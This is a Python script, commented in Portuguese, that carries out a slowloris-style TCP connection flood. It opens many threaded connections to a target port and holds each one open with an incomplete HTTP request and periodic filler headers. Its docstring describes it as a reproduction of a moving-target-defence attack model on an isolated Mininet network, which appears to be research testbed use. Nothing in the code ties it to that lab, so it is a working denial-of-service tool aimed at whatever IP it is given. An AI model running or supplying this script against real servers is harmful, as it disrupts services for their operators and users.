"""Flood de conexoes TCP (exaustao de conexao) a partir do namespace do atacante.

Abre muitas conexoes TCP para a porta 80 e as mantem abertas enviando apenas um
cabecalho HTTP incompleto, prendendo o servidor HTTP de thread unica da sonda
(estilo slowloris). E a realizacao pratica do modelo de ataque do RE-MTD, que
esgota a capacidade de conexoes do servico. Realiza o ataque "TCP" do SMART
(MHDDoS `TCP <ip>:80 ...`) sem depender do MHDDoS. Rede Mininet isolada.

Uso: conn_flood.py <ip> <porta> <conexoes>
"""
import socket
import sys
import threading
import time


def hold(ip, port):
    """Mantem uma conexao aberta com requisicao incompleta, reconectando se cair."""
    while True:
        s = None
        try:
            s = socket.create_connection((ip, port), timeout=2)
            # cabecalho incompleto: o servidor fica esperando o resto do pedido
            s.sendall(b"GET / HTTP/1.1\r\n")
            while True:
                # cabecalhos extras periodicos mantem a conexao viva sem concluir
                s.sendall(b"X-keep: alive\r\n")
                time.sleep(5)
        except Exception:
            if s is not None:
                try:
                    s.close()
                except Exception:
                    pass
            time.sleep(0.5)


if __name__ == "__main__":
    ip, port, conns = sys.argv[1], int(sys.argv[2]), int(sys.argv[3])
    for _ in range(conns):
        threading.Thread(target=hold, args=(ip, port), daemon=True).start()
    while True:
        time.sleep(3600)
